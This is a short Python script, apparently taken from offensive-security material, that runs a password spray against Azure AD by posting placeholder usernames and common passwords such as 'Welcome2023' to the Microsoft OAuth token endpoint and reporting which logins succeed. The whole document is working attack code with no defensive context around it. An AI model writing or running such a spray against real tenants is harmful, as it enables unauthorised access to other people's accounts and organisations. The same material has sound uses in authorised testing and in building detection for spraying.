import requests
# Define a list of usernames and common passwords for the password spray attack
usernames = ['user1@domain.com', 'user2@domain.com', 'user3@domain.com']
common_passwords = ['Password123', 'Welcome2023', 'AzureAdmin2023']

# Azure AD OAuth token endpoint
token_url =
'https://login.microsoftonline.com/{tenant_id}/oauth2/v2.0/token'

# Attempt login for each user with each common password
for username in usernames:
    for password in common_passwords:
        response = requests.post(token_url, data={
            'client_id': 'your-client-id',
            'username': username,
            'password': password,
            'grant_type': 'password',
            'scope': 'openid'
        })

        if response.status_code == 200:
            print(f"Login successful for {username} with password {password}")
        else:
            print(f"Login failed for {username} with password {password}")
